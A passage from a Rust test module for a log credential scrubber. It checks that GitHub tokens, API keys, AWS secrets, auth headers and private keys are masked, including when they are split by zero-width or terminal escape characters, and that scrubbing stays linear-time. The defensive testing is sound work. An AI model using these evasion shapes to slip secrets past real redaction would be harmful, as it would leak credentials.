            SMALL_BOUND + Duration::from_secs(1)
        };
        let err = scales_linearly(runaway, 1, 8, 16).unwrap_err();
        assert_eq!(err.big, None);
        assert_eq!(seen, 1);
        // A big-size hang stops at once too: one big call, one round.
        let mut calls = 0;
        let hang = |n: usize| {
            calls += 1;
            if n > 100_000 {
                HANG_BOUND + Duration::from_secs(1)
            } else {
                ms(n)
            }
        };
        assert!(scales_linearly(hang, 16_000, 128_000, 16).is_err());
        assert_eq!(calls, 3 + 1);
    }

    /// chela#370: the wall budget is a multiple of the measured small-size round, so a load
    /// that slows every sample cannot cut the later rounds that absorb the noise. The floor
    /// still holds when the round is fast.
    #[test]
    fn scale_budget_follows_the_small_round_with_a_floor() {
        let floor = SCALE_BUDGET_FLOOR;
        assert_eq!(scale_budget(Duration::from_millis(100), floor), floor);
        assert_eq!(
            scale_budget(Duration::from_secs(2), floor),
            Duration::from_secs(60)
        );
        assert_eq!(scale_budget(Duration::ZERO, floor), floor);
        assert_eq!(scale_budget(Duration::MAX, floor), Duration::MAX);
    }

    /// chela#370: a check whose early rounds are all loaded and whose later round is quiet
    /// passes, even when the elapsed time is already over the floor. The clock is a fake one
    /// that every sample advances by 10 ms, so the test is exact on any host. With the old
    /// fixed budget (the floor alone) this stops after round 3 and fails.
    #[test]
    fn a_late_quiet_round_is_not_cut_by_the_floor() {
        let now = std::cell::Cell::new(Duration::ZERO);
        let mut big_calls = 0;
        let run = |n: usize| {
            now.set(now.get() + Duration::from_millis(10));
            if n < 100_000 {
                return Duration::from_micros(n as u64);
            }
            big_calls += 1;
            // Rounds 1 to 3 (2 big samples each) are loaded; round 4 is quiet.
            if big_calls <= 6 {
                Duration::from_secs(1)
            } else {
                Duration::from_micros(n as u64)
            }
        };
        // Round 1 small = 3 x 10 ms, so the budget is 900 ms; rounds 1 to 3 end at 150 ms
        // (over the 1 ms floor, under the budget), round 4 passes.
        let floor = Duration::from_millis(1);
        let got = scales_linearly_with(run, 16_000, 128_000, 16, floor, || now.get());
        assert_eq!(got, Ok(()));
        assert_eq!(big_calls, 8);
    }

    /// chela#370: the budget still ends a check that keeps failing. On the fake clock a small
    /// sample takes 10 ms, so the budget is 30 x 30 ms = 900 ms. Big samples of 10 ms make
    /// 150 ms by round 3 (under the budget), so all 8 rounds run. Big samples of 1 s make
    /// about 6 s by round 3 (over it), so the check stops after round 3.
    #[test]
    fn a_failing_check_stops_once_over_its_budget() {
        let rounds = |big_ms: u64| {
            let now = std::cell::Cell::new(Duration::ZERO);
            let mut big_calls = 0;
            let run = |n: usize| {
                let big = n > 100_000;
                big_calls += usize::from(big);
                now.set(now.get() + Duration::from_millis(if big { big_ms } else { 10 }));
                // Never linear: the big size reports 20 s against 10 ms.
                Duration::from_millis(if big { 20_000 } else { 10 })
            };
            let floor = Duration::from_millis(1);
            let got = scales_linearly_with(run, 16_000, 128_000, 16, floor, || now.get());
            assert!(got.is_err());
            big_calls / 2
        };
        assert_eq!(rounds(10), 8);
        assert_eq!(rounds(1000), 3);
    }

    /// chela#370: a failure with no small-size run (the 1 MiB ceiling) has no ratio. It
    /// used to divide by ~0 and print ~3e10.
    #[test]
    fn a_failure_without_a_small_time_has_no_ratio() {
        let fail = ScaleFail::new(Duration::ZERO, Some(HANG_BOUND + Duration::from_secs(1)));
        assert_eq!(fail.ratio, 0.0, "{fail:?}");
        let fail = ScaleFail::new(Duration::from_secs(2), Some(Duration::from_secs(40)));
        assert_eq!(fail.ratio, 20.0);
        assert_eq!(ScaleFail::new(Duration::from_secs(2), None).ratio, 0.0);
    }

    // chela#1295 (tester round 3, F4): every adversarial shape scrubs in linear time. The
    // ratio check below is the guard: 4x the input must cost well under 16x the time. The 30 s
    // bound only catches a hang, because a shared loaded runner can make a linear debug scrub
    // take over 2 s (chela#1401).
    #[test]
    fn adversarial_shapes_scrub_in_linear_time() {
        use std::time::Instant;
        let shapes = [
            ("Authorization: Custom ", "a=;"),
            ("Authorization: Digest a=", "\\"),
            ("", "authorization=A b=\"x\" "),
            ("", "response=\""),
            ("x password=", "a,"),
            ("Authorization: Digest ", "a=\"x\", "),
            ("", "Authorization: Bearer abc "),
            ("", "[\"authorization\", \"x\"] "),
            ("", "x password=hunter2222;"),
        ];
        let mut slow = Vec::new();
        for (head, unit) in shapes {
            let time = |bytes: usize| {
                let text = format!("{head}{}", unit.repeat(bytes / unit.len()));
                let start = Instant::now();
                let _ = scrub_one_line(&text);
                start.elapsed()
            };
            // 4x the input must cost under 10x the time (quadratic is ~16x), judged by
            // `scales_linearly` so one loaded sample does not fail (chela#62). The first
            // failing shape ends the test: the rest would only repeat the wait.
            if let Err(fail) = scales_linearly(time, 64 * 1024, 256 * 1024, 10) {
                slow.push((head, unit, fail));
                break;
            }
        }
        assert_eq!(slow, Vec::new());
    }

    // chela#1417: the best-of-N timing helper stops at the first run over the bound, so a
    // hang costs one run, not every remaining run of every shape.
    #[test]
    fn best_of_bounded_stops_after_one_over_bound_run() {
        use std::time::Duration;
        let bound = Duration::from_secs(30);
        let mut calls = 0;
        let got = best_of_bounded(
            || {
                calls += 1;
                Duration::from_secs(31)
            },
            27,
            bound,
        );
        assert_eq!(calls, 1);
        assert_eq!(got, Duration::from_secs(31));
        // Under the bound, every run is taken and the minimum is returned.
        let mut samples = [
            Duration::from_millis(5),
            Duration::from_millis(2),
            Duration::from_millis(9),
        ]
        .into_iter();
        let mut taken = 0;
        let got = best_of_bounded(
            || {
                taken += 1;
                samples.next().unwrap_or_default()
            },
            3,
            bound,
        );
        assert_eq!((taken, got), (3, Duration::from_millis(2)));
    }

    // chela#1295: inputs where one scrub left a shape a second scrub would mask (found by a
    // fixed-point fuzz) now reach the fixed point in one call.
    #[test]
    fn scrub_one_line_reaches_its_fixed_point() {
        let inputs = [
            "=\u{a0} [\"authorization\", \"x=$\u{a0}{\r(Authorization: \\(Authorization: \"éBearer \";",
            "'Bearer ;,'Z'\\\\}[\"authorization\", \"😀\r\rx=\\r\\n\\t$=",
            "[\"authorization\", \"x=Digest éaZ)éDigest *=Z;*\\r\\n\\tx=Bearer \"é",
        ];
        let unstable: Vec<&str> = inputs
            .into_iter()
            .filter(|raw| {
                let once = scrub_one_line(raw);
                scrub_one_line(&once) != once || !once.contains("[REDACTED:")
            })
            .collect();
        assert_eq!(unstable, Vec::<&str>::new());
    }

    #[test]
    fn credential_patterns_compile() {
        assert_eq!(patterns().len(), PATTERNS.len());
        assert!(PATTERNS[GLUED_SK].0.starts_with("sk-["));
        let labels = [AUTH_HEADER, AUTH_WORD, AUTH_TUPLE, AUTH_PARAM].map(|i| PATTERNS[i].1);
        assert_eq!(labels, ["auth-header", "auth", "auth-header", "auth-param"]);
    }

    /// chela#1012 addendum B: credentials in ordinary syntax — a glued `sk-` key, a glued
    /// AWS key id, an upper-case URL scheme. Fake shapes built at runtime.
    #[test]
    fn scrub_catches_glued_and_upper_case_shapes() {
        let a = "J".repeat(36);
        let cases = [
            (format!("x sk-{a}"), "x [REDACTED:api-key]".to_string()),
            (format!("xsk-{a}"), "x[REDACTED:api-key]".to_string()),
            (
                format!("apikeysk-proj-{}", "a".repeat(30)),
                "apikey[REDACTED:api-key]".to_string(),
            ),
            (
                format!("ASIA{}suffix", "A".repeat(16)),
                "[REDACTED:aws-key-id]suffix".to_string(),
            ),
            (
                format!("xAKIA{}", "B".repeat(16)),
                "x[REDACTED:aws-key-id]".to_string(),
            ),
            (
                format!("HTTPS://user:{a}@example.invalid/p"),
                "HTTPS://[REDACTED:userinfo]@example.invalid/p".to_string(),
            ),
        ];
        for (input, want) in cases {
            assert_eq!(pattern_scrub(&input), want, "{input}");
        }
        // No false positive on prose, ids, hashes or Thai.
        for benign in [
            "skip- task- ghost_",
            "task-abcdefghijklmnopqrstuvwxyz",
            "run the subtask-identifier_for_runner now",
            "31012a2ea460ac6374866f3569d77f26ead87e05",
            "4c124152-25fb-4fac-b342-09705bdfe493",
            "สวัสดีครับ",
            "ASIA PACIFIC",
        ] {
            assert_eq!(pattern_scrub(benign), benign, "{benign}");
        }
    }

    /// chela#1012 addendum A: overlapping spans merge, so a short known value inside a
    /// token cannot uncover the token's remainder; a known span covering the whole match
    /// keeps its name.
    #[test]
    fn replace_spans_merges_overlaps() {
        let tok = format!("ghp_{}", "J".repeat(36));
        let text = format!("a {tok} b");
        let mut spans = pattern_spans(&text);
        spans.push(Span {
            range: 2..8,
            label: "PREFIX".into(),
            known: true,
        });
        assert_eq!(replace_spans(&text, spans), "a [REDACTED:github-token] b");
        let mut spans = pattern_spans(&text);
        spans.push(Span {
            range: 2..2 + tok.len(),
            label: "GH".into(),
            known: true,
        });
        assert_eq!(replace_spans(&text, spans), "a [REDACTED:GH] b");
    }

    /// B11 r2 T1 (N1, B1): a token split by a character the sanitizer strips is not
    /// re-joined into a printed canonical token.
    #[test]
    fn scrub_one_line_rejoined_token_is_redacted() {
        let half = "J".repeat(18);
        for sep in [
            "\u{200B}", "\u{00AD}", "\u{202E}", "\u{1b}", "\u{0}", "\u{7}", "\u{9b}", "\u{FEFF}",
        ] {
            let out = scrub_one_line(&format!("err: ghp_{half}{sep}{half} end"));
            assert!(
                !out.contains(&format!("ghp_{}", "J".repeat(36))),
                "{sep:?} -> {out:?}"
            );
            assert_eq!(out.matches("[REDACTED:github-token]").count(), 1, "{out:?}");
        }
    }

    /// B11 r2 T2 (I1): the printed line is a fixed point of the scrub.
    #[test]
    fn scrub_one_line_is_a_fixed_point() {
        let half = "J".repeat(18);
        let v = "Q".repeat(40);
        let mut corpus = vec![
            format!("-----BEGIN RSA PRIVATE KEY-----\nMHcC{v}\n-----END RSA PRIVATE KEY-----"),
            format!("Authorization: Bearer {v}"),
            format!("https://user:{v}@example.invalid/x"),
            format!("eyJ{0}.eyJ{0}.{0}", "x".repeat(10)),
            "ไทย 👨\u{200D}💻 \u{200C} สวัสดี".to_string(),
            "err\u{2028}x\r\u{1b}[2Jy\u{00AD}z".to_string(),
        ];
        for sep in ["\u{200B}", "\u{0}", "\u{1b}", "\u{FEFF}"] {
            corpus.push(format!("a ghp_{half}{sep}{half} b"));
        }
        for x in corpus {
            let once = scrub_one_line(&x);
            assert_eq!(scrub_one_line(&once), once, "{x:?}");
        }
    }

    #[test]
    fn ordinary_scrubs_mask_hidden_splits() {
        let body = "J".repeat(36);
        for (split, hidden) in [
            (9, "\u{200b}"),
            (9, "\u{2060}"),
            (9, "\u{ad}"),
            (9, "\u{feff}"),
            (9, "\u{34f}"),
            (9, "\u{fe0f}"),
            (9, "\u{180e}"),
            (9, r"\u200b"),
            (9, r"\u2060"),
            (9, r"\u00ad"),
            (9, r"\uFEFF"),
            (9, r"\u034f"),
            (9, r"\uFE0F"),
            (9, r"\u180e"),
            (9, "\x1b[31m"),
            (9, "\x1b]0;title\x07"),
            (9, "\x1bPdata\x1b\\"),
            (9, "\x1b(B"),
            (9, "\u{9b}31m"),
            (9, "\u{9d}title\u{9c}"),
            (9, r"\u001b[31m"),
            (9, r"\u009b31m"),
            (9, r"\u001b]0;title\u009c"),
            (9, r"\u001b]C:\work\u0007"),
            (9, "\u{9d}C:\\work\x07"),
            (9, r"\u009dC:\work\u009c"),
            (9, "\x1bp"),
        ] {
            let input = format!(
                "before ghp_{}{hidden}{} after",
                &body[..split],
                &body[split..]
            );
            for scrub in [pattern_scrub, scrub_one_line] {
                assert_eq!(
                    scrub(&input),
                    "before [REDACTED:github-token] after",
                    "{hidden:?}"
                );
            }
        }
    }

    #[test]
    fn hidden_splits_keep_old_generic_output_and_carry() {
        for gap in ["\u{2060}", "\u{ad}", r"\u2060", "\x1b[32m"] {
            for text in [
                format!("pass{gap}word=disabled"),
                format!("struct Settings {{ api_{gap}token: Option<String> }}"),
                format!("Autho{gap}rization: Example diagnostic trailing"),
                format!("Bea{gap}rer Qz8ExampleDiagnostic trailing"),
                format!("https://user:pa{gap}ss@example.invalid"),
                format!("-----BE{gap}GIN PRIVATE KEY-----\nexample header, not a key"),
                format!("eyJabcd{gap}efgh.eyJabcdefgh.signature"),
            ] {
                assert_old_scrubs(&text);
            }
            for open_gap in ["", gap] {
                let open = format!("-----BE{open_gap}GIN PRIVATE KEY-----\n");
                let close = format!("-----E{gap}ND PRIVATE KEY-----\n");
                let mut old = PemCarry::Clear;
                let mut new = PemCarry::Clear;
                for text in [
                    open.as_str(),
                    "illustrated body\n",
                    &close,
                    "status ready\n",
                ] {
                    assert_eq!(
                        credential_scrub_carry(text, &mut new),
                        without_hidden_splits(|| credential_scrub_carry(text, &mut old)),
                        "{open:?} {text:?}"
                    );
                    assert_eq!(new, old, "{open:?} {text:?}");
                }
            }
        }
    }

    fn assert_old_scrubs(text: &str) {
        for scrub in [pattern_scrub, scrub_one_line, |t: &str| {
            credential_scrub_carry(t, &mut PemCarry::Clear)
        }] {
            assert_eq!(
                scrub(text),
                without_hidden_splits(|| scrub(text)),
                "{text:?}"
            );
        }
    }

    #[test]
    fn hidden_splits_preserve_terminal_boundaries_and_tails() {
        let value = "Qz8".repeat(12);
        let text = format!("prefix\x1b]title\x07pay\u{2060}load token={value}");
        assert!(!pattern_scrub(&text).contains(&value));
        let text = format!("prefix\x1b]title\x07to\u{2060}ken={value}");
        assert_old_scrubs(&text);
        for gap in ["\u{2060}", "\x1b[0m", r"\u001b[0m"] {
            let intact = format!("before ghp_{value} and after");
            let split = format!("before ghp_{}{gap}{} and after", &value[..6], &value[6..]);
            for scrub in [pattern_scrub, scrub_one_line, |t: &str| {
                credential_scrub_carry(t, &mut PemCarry::Clear)
            }] {
                assert_eq!(scrub(&split), without_hidden_splits(|| scrub(&intact)));
            }
        }
        for gap in ["\x1b[0m", "\u{2060}", r"\u001b[0m"] {
            for tail in [" after", "!after", "", ".after"] {
                for prefix in ["ghp_", "sk-"] {
                    assert_old_scrubs(&format!("before {prefix}{value}{gap}{tail}"));
                }
            }
        }
        for prefix in ["ghp_", "sk-"] {
            assert_old_scrubs(&format!("{prefix}{value}\u{85}X"));
        }
        assert_eq!(
            pattern_scrub(&format!("before ghp_{value}\x1b[0mafter")),
            "before [REDACTED:github-token]"
        );
        for tail in [
            "\x1b[123",
            "\x1b]unfinished title",
            "\u{9d}unfinished title",
        ] {
            let text = format!("before gh\u{200b}p_{value}{tail}");
            assert!(!pattern_scrub(&text).contains(&value));
        }
    }

    #[test]
    fn hidden_splits_scan_in_linear_time() {
        use std::time::Instant;
        for unit in [
            "c\u{2060}",
            "c\x1b[31m",
            "c\\u001b]title",
            "c\x1b]title",
            "c\u{9d}\\t",
            "\\u001b]\\t",
        ] {
            let time = |n| {
                let text = unit.repeat(n);
                let start = Instant::now();
                assert_eq!(pattern_scrub(&text), text);
                start.elapsed()
            };
            assert!(scales_linearly(time, 8_192, 32_768, 10).is_ok(), "{unit:?}");
        }
    }

    fn without_hidden_splits<T>(f: impl FnOnce() -> T) -> T {
        HIDDEN_SPLITS.set(false);
        let out = f();
        HIDDEN_SPLITS.set(true);
        out
    }

    #[test]
    fn hidden_splits_one_line_is_a_fixed_point() {
        let body = "Qz8".repeat(12);
        for opener in ["ghp_", "sk-proj-"] {
            for cut in 1..body.len() {
                for gap in [
                    "\u{2060}",
                    "\u{ad}",
                    r"\u2060",
                    "\x1b[32m",
                    "\x1b]title\x07",
                ] {
                    for (before, after) in [
                        ("before ", " trailing"),
                        ("Authorization: Bearer ", " trailing"),
                        ("Authorization: Example ", " trailing"),
                        ("x-api-key: ", " trailing"),
                        ("token=", " trailing"),
                        ("password=\"", "\" trailing"),
                        ("password: ", " trailing"),
                    ] {
                        let input = format!(
                            "{before}{opener}{}{gap}{}{after}",
                            &body[..cut],
                            &body[cut..]
                        );
                        let once = scrub_one_line(&input);
                        let old = without_hidden_splits(|| scrub_one_line(&input));
                        // Unchanged inputs keep even the old pipeline's existing exceptions.
                        if once != old || without_hidden_splits(|| scrub_one_line(&old)) == old {
                            assert_eq!(scrub_one_line(&once), once, "{input:?}");
                        }
                    }
                }
            }
        }
    }

    fn hidden_split_comparison(per_seed: usize) {
        for mut seed in [1_u64, 7, 41, 601, 2026, 99_991] {
            for i in 0..per_seed {
                let (mut text, mut secrets) = p40_doc(&mut seed);
                let body = format!("J{:016X}K{:016X}QZ", seed, seed.rotate_left(31));
                let token = format!("ghp_{body}");
                let cut = (seed as usize) % (token.len() + 1);
                let sep = [
                    "",
                    "\u{200d}",
                    "\u{ad}",
                    r"\u2060",
                    "\x1b[31m",
                    "\u{9d}title\u{9c}",
                ][i % 6];
                text.push_str(&format!(" {}{sep}{} end", &token[..cut], &token[cut..]));
                secrets.push(body);
                for sink in [pattern_scrub, scrub_one_line, |t: &str| {
                    credential_scrub_carry(t, &mut PemCarry::Clear)
                }] {
                    let old = without_hidden_splits(|| sink(&text));
                    let new = sink(&text);
                    assert!(
                        p40_leaks(&new, &old, &secrets).is_empty(),
                        "{text:?}\n{old:?}\n{new:?}"
                    );
                }
            }
        }
    }

    #[test]
    fn hidden_splits_only_add_masks() {
        hidden_split_comparison(60);
    }

    #[test]
    #[ignore = "extended seeded comparison"]
    fn hidden_splits_only_add_masks_extended() {
        hidden_split_comparison(10_000);
    }

    #[test]
    fn hidden_splits_keep_ordinary_text() {
        for text in [
            "ภาษาไทย 👩\u{200d}💻 ☀\u{fe0f} a\u{200c}b",
            "עברית\u{200f} and العربية",
            "soft\u{ad}hyphen",
            "\x1b[32mINFO\x1b[0m compiled",
            "+ a\u{2060}b\n- old",
            "/tmp/chela/work\\users\\docs",
            "a3f4dfcc141b2f357ec1527443404b0d13db8384",
        ] {
            assert_eq!(pattern_scrub(text), text);
            assert_eq!(
                scrub_one_line(text),
                without_hidden_splits(|| scrub_one_line(text))
            );
        }
    }

    #[test]
    #[ignore = "repository documentation corpus"]
    fn hidden_splits_keep_decorated_docs() {
        let docs = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("../../docs");
        let mut paths: Vec<_> = std::fs::read_dir(docs)
            .unwrap()
            .map(|entry| entry.unwrap().path())
            .filter(|path| path.extension().and_then(|s| s.to_str()) == Some("md"))
            .collect();
        paths.sort_unstable();
        for mut seed in [601_u64, 2060] {
            for path in &paths {
                let input = std::fs::read_to_string(path).unwrap();
                for line in input.lines() {
                    if without_hidden_splits(|| pattern_scrub(line)) != line {
                        continue;
                    }
                    let mut decorated = String::new();
                    for c in line.chars() {
                        seed ^= seed << 13;
                        seed ^= seed >> 7;
                        seed ^= seed << 17;
                        if seed % 17 == 0 {
                            decorated.push_str(
                                ["\u{200b}", "\u{ad}", "\u{2060}", "\x1b[32m", "\x1b[0m"]
                                    [(seed / 17 % 5) as usize],
                            );
                        }
                        decorated.push(c);
                    }
                    assert_old_scrubs(&decorated);
                }
            }
        }
    }

    /// Colour inside a credential is masked; benign scripts and emoji stay unchanged.
    #[test]
    fn scrub_one_line_masks_colour_split_and_keeps_benign_text() {
        let half = "J".repeat(18);
        assert_eq!(
            scrub_one_line(&format!("ghp_{half}\u{1b}[31m{half}")),
            "[REDACTED:github-token]"
        );
        let benign = "ไทย 👨\u{200D}💻 a\u{200C}b — ok";
        assert_eq!(scrub_one_line(benign), benign);
    }

    /// B11 r2 T8 (N3, B9): back-to-back GitHub tokens leave no 20+ run of the body.
    #[test]
    fn scrub_back_to_back_github_tokens() {
        let tok = format!("ghp_{}", "J".repeat(36));
        for n in [2, 3] {
            let out = pattern_scrub(&tok.repeat(n));
            assert!(!out.contains(&"J".repeat(20)), "{out}");
        }
    }

    /// B11 r2 T9 (N4, B10): a header inside a JSON string (backslash-escaped quotes).
    #[test]
    fn scrub_escaped_json_header() {
        let v = "Zq8".repeat(12);
        let out = pattern_scrub(&format!(r#"{{\"x-api-key\": \"{v}\"}}"#));
        assert!(!out.contains("Zq8"), "{out}");
        assert!(out.contains("[REDACTED:auth-header]"), "{out}");
    }

    /// chela#1014 addendum D: a stderr line is scrubbed AND made control-free.
    #[test]
    fn scrub_one_line_redacts_and_sanitizes() {
        let tok = format!("ghp_{}", "K".repeat(36));
        let line = scrub_one_line(&format!("err\u{2028}{tok}\r\u{1b}[2Jx\u{00AD}y"));
        assert_eq!(line, "err [REDACTED:github-token] [2Jxy");
    }

    /// B16 T7 (AC7, chela#1050): every S1-S5 vector is a pair — one that must go, one that
    /// must stay. Fake shapes built at runtime.
    fn stays(input: &str) {
        assert_eq!(pattern_scrub(input), input, "{input}");
    }

    fn goes(input: &str, needle: &str) {
        let out = pattern_scrub(input);
        assert!(!out.contains(needle), "{input} -> {out}");
        assert!(out.contains("[REDACTED:"), "{input} -> {out}");
    }

    #[test]
    fn s1_bearer_basic_token_do_not_cross_a_newline_and_token_needs_a_key_shape() {
        // A value on the NEXT line is not this keyword's value.
        stays("the bearer\nabcdefghijklmnopqrstuvwxyz is prose");
        stays("basic\nabcdefghijklmnopqrstuvwxyz");
        goes(
            "bearer \t abcdefghijklmnopqrstuvwxyz",
            "abcdefghijklmnopqrstuvwxyz",
        );
        // `token` alone: prose stays, a key-shaped run goes.
        stays("token authentication-flow");
        goes("token abcDEF0123456789xyz", "abcDEF0123456789xyz");
        goes("token 0123456789abcdefghij", "0123456789abcdefghij");
        // `bearer` / `basic` keep the old rule.
        goes("Bearer authentication-flow-x", "authentication-flow-x");
    }

    #[test]
    fn s2_glued_sk_needs_uppercase_percent_escape_or_digit_after_a_non_vowel() {
        goes(
            "xsk-0123456789abcdef0123456789abcdef",
            "0123456789abcdef0123456789abcdef",
        );
        stays("disk-0123456789abcdef0123456789abcdef");
        stays("desk-0123456789abcdef0123456789abcdef");
        stays("kiosk-0123456789abcdef0123456789abcdef");
        stays("TASK-0123456789abcdef0123456789abcdef");
        stays("subtask-0123456789abcdef0123456789abcdef");
        stays("task-20261124T101500-1234567890");
        stays("subtask-abcdefghijklmnopqrstuvwxyzabcdef");
        goes("xsk-AbCdEf0123456789AbCdEf01", "AbCdEf0123456789AbCdEf01");
        goes(
            "key%3Dsk-abcdefghijklmnopqrstuvwx",
            "abcdefghijklmnopqrstuvwx",
        );
        // A `%` that is not a percent-escape does not count.
        stays("key%zzsk-abcdefghijklmnopqrstuvwx");
        // The unglued and sub-prefixed forms are unchanged.
        goes("x sk-abcdefghijklmnopqrstuvwx", "abcdefghijklmnopqrstuvwx");
        goes(
            "apikeysk-proj-abcdefghijklmnopqrstuvwx",
            "abcdefghijklmnopqrstuvwx",
        );
    }

    #[test]
    fn s3_aws_key_id_must_end_at_a_non_alphanumeric() {
        stays("ASIAPACIFICSOUTHEAST12345");
        goes("AKIAIOSFODNN7EXAMPLE", "IOSFODNN7EXAMPLE");
        goes("xAKIAIOSFODNN7EXAMPLE,", "IOSFODNN7EXAMPLE");
        goes("id=AKIAIOSFODNN7EXAMPLE\n", "IOSFODNN7EXAMPLE");
    }

    #[test]
    fn s4_new_prefixes() {
        let a = "Ab1".repeat(8);
        goes(&format!("t xapp-1-{a}"), &a);
        stays("xapp-short");
        for pre in ["glptt", "gldt", "glrt"] {
            goes(&format!("x {pre}-{a}"), &a);
        }
        stays("glrt-short");
        let v = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
        assert_eq!(v.len(), 40);
        for text in [
            format!("aws_secret_access_key = {v}"),
            format!("AWS_SECRET_ACCESS_KEY={v}"),
            format!(r#"{{"aws_secret_access_key": "{v}"}}"#),
        ] {
            let out = pattern_scrub(&text);
            assert!(!out.contains("wJalrXUtnF"), "{out}");
            assert!(out.contains("[REDACTED:aws-secret]"), "{out}");
        }
        let out = pattern_scrub(&format!("aws_secret_access_key={v}"));
        assert!(
            out.starts_with("aws_secret_access_key="),
            "name stays: {out}"
        );
        stays("aws_secret_access_key=tooshort");
        stays(&format!("aws_secret_access_key_x={}", "A".repeat(10)));
    }

    #[test]
    fn s5_header_arrow_quoted_bearer_lowercase_pem_and_putty() {
        let v = "Zq8".repeat(12);
        goes(&format!("Authorization => {v}"), &v);
        goes(&format!("{{\"Authorization\" => \"{v}\"}}"), &v);
        goes(&format!(r#"Bearer "{v}""#), &v);
        goes(&format!(r#"Bearer \"{v}\""#), &v);
        goes(&format!("Basic '{v}'"), &v);
        stays(r#"Bearer "short""#);
        let pem =
            format!("-----begin rsa private key-----\nMHcC{v}\n-----end rsa private key-----");
        let out = pattern_scrub(&format!("a {pem} b"));
        assert_eq!(out, "a [REDACTED:private-key] b");
        stays("-----begin public key-----");
        let putty = format!(
            "PuTTY-User-Key-File-3: ssh-ed25519\nEncryption: none\nPublic-Lines: 1\nAAAA\nPrivate-Lines: 1\n{v}\nPrivate-MAC: 0123abcd\nafter"
        );
        let out = pattern_scrub(&putty);
        assert_eq!(out, "[REDACTED:private-key]\nafter");
        // No MAC line: to the end of the text.
        let out = pattern_scrub(&format!("x PuTTY-User-Key-File-2: ssh-rsa\n{v}"));
        assert_eq!(out, "x [REDACTED:private-key]");
        stays("PuTTY-User-Key-File is a format name");
    }

    /// chela#1075 B21: the shared corpus. Every `both` and `full` row is hidden by the
    /// producer scrub, every `stays` row is unchanged; the light TUI scrub reads the same file.
    #[test]
    fn corpus_rows_hold_for_the_producer_scrub() {
        let corpus = include_str!("../../../ci/fixtures/scrub-corpus.tsv");
        let mut rows = 0;
        for line in corpus
            .lines()
            .filter(|l| !l.starts_with('#') && !l.is_empty())
        {
            let mut cols = line.splitn(4, '\t');
            let (kind, input, secret, tail) = (
                cols.next().unwrap(),
                cols.next().expect("input column"),
                cols.next().unwrap_or(""),
                cols.next().unwrap_or(""),
            );
            rows += 1;
            match kind {
                "both" | "full" => {
                    assert!(!secret.is_empty(), "{line}");
                    goes(input, secret);
                }
                "tail" => {
                    let out = pattern_scrub(input);
                    assert!(!out.contains(secret), "{input} -> {out}");
                    assert!(out.contains("[REDACTED:"), "{input} -> {out}");
                    assert!(out.contains(tail), "tail kept: {input} -> {out}");
                }
                "stays" => stays(input),
                other => panic!("unknown corpus kind {other:?}"),
            }
        }
        assert!(rows >= 20, "corpus too small: {rows}");
    }

    /// B21 3c: a header name and its value as two elements of an array or tuple.
    #[test]
    fn s6_header_name_value_pair_shapes() {
        let v = "Zq8".repeat(12);
        goes(&format!(r#"["Authorization", "{v}"]"#), &v);
        goes(&format!(r#"["authorization","Bearer {v}"]"#), &v);
        goes(&format!("('X-Api-Key', '{v}')"), &v);
        goes(&format!(r#"{{\"cmd\": [\"Authorization\", \"{v}\"]}}"#), &v);
        // The `-H` argv form and the plain header form.
        goes(&format!(r#"curl -H "Authorization: Bearer {v}" u"#), &v);
        goes(&format!(r#"["-H", "Authorization: Bearer {v}"]"#), &v);
        // The name stays readable; a non-credential name or prose list is untouched.
        let out = pattern_scrub(&format!(r#"["Authorization", "{v}"]"#));
        assert!(out.starts_with(r#"["Authorization", ""#), "{out}");
        stays(r#"["Content-Type", "application/json-with-a-long-value"]"#);
    }

    /// B21 3c: `token` with an explicit separator is a strong signal, so an all lower-case
    /// value goes; the space form and longer words keep the old rule.
    #[test]
    fn s7_token_with_a_separator() {
        let low = "abcdefghijklmnopqrstuvwxyz";
        goes(&format!("token={low}"), low);
        goes(&format!("token: {low}"), low);
        goes(&format!(r#"{{"token":"{low}"}}"#), low);
        goes(&format!(r#"{{\"token\": \"{low}\"}}"#), low);
        goes(&format!("TOKEN = {low}"), low);
        let out = pattern_scrub(&format!("token={low}"));
        assert!(out.starts_with("token="), "name stays: {out}");
        stays("token authentication-flow");
        stays("invalid token");
        // chela#44 rule A: a short value under `token=` is masked too.
        goes("token=short", "short");
        stays("tokenizer=some-long-lowercase-identifier-name");
        stays("max_token: reached-the-limit-of-the-model");
        stays("token_limit=1000000000000000");
        stays("tokens=abcdefghijklmnopqrstuvwxyz");
    }

    /// B30 (chela#1075): benign status words and `token` false positives stay readable.
    #[test]
    fn s9_benign_header_words_stay_and_token_false_positives_stay() {
        // B30 (chela#1075): a status word after an auth-header name is not a credential.
        stays("Authorization: required");
        stays("authorization: Missing");
        stays("x-api-key: none");
        // The same words as part of a real value, or a real value, still go.
        let v = "Zq8".repeat(12);
        goes(&format!("Authorization: {v}"), &v);
        goes(&format!("Authorization: Bearer {v}"), &v);
        goes("Authorization: requiredsecret99", "requiredsecret99");
        // A scheme before a status-looking word is still a credential.
        goes("Authorization: Bearer none", "none");
        goes("Authorization: Bearer required", "required");
        // `token` with a separator: short or status values stay, a long lower-case one goes.
        stays("token: required");
        // chela#44 rule A: `token=` owns its value whatever it reads like, except the exact
        // non-secret forms; chela#440: `None` is one of them.
        stays("token=none");
        goes("token=none1", "none1");
        goes(
            "token=abcdefghijklmnopqrstuvwxyz",
            "abcdefghijklmnopqrstuvwxyz",
        );
        // Header lists and argv shapes (re-checked: covered by the B21 patterns).
        goes(&format!(r#"["-H","Authorization: Bearer {v}"]"#), &v);
        goes(&format!(r#"curl -H "Authorization: Bearer {v}" u"#), &v);
        goes(&format!(r#"["Authorization","Bearer {v}"]"#), &v);
        // Re-check of the #1050 prefixes against the merged patterns.
        let t = "A1b2C3d4E5".repeat(2);
        for pre in ["xapp-1-", "glptt-", "gldt-", "glrt-"] {
            goes(&format!("x {pre}{t}"), &t);
        }
        let k = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
        goes(&format!("aws_secret_access_key = \"{k}\""), k);
    }

    /// B21 3c: the upper-case env form of the AWS secret, a glued `xapp-`, and a value one
    /// character short.
    #[test]
    fn s8_prefix_variants() {
        let v = "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY";
        goes(&format!("export AWS_SECRET_ACCESS_KEY={v}"), "wJalrXUtnF");
        stays(&format!("aws_secret_access_key={}", &v[..39]));
        goes("tokxapp-1-FAKEFAKEFAKE", "FAKEFAKEFAKE");
        goes("xapp-1-FAKEFAKEFAKE", "FAKEFAKEFAKE");
    }

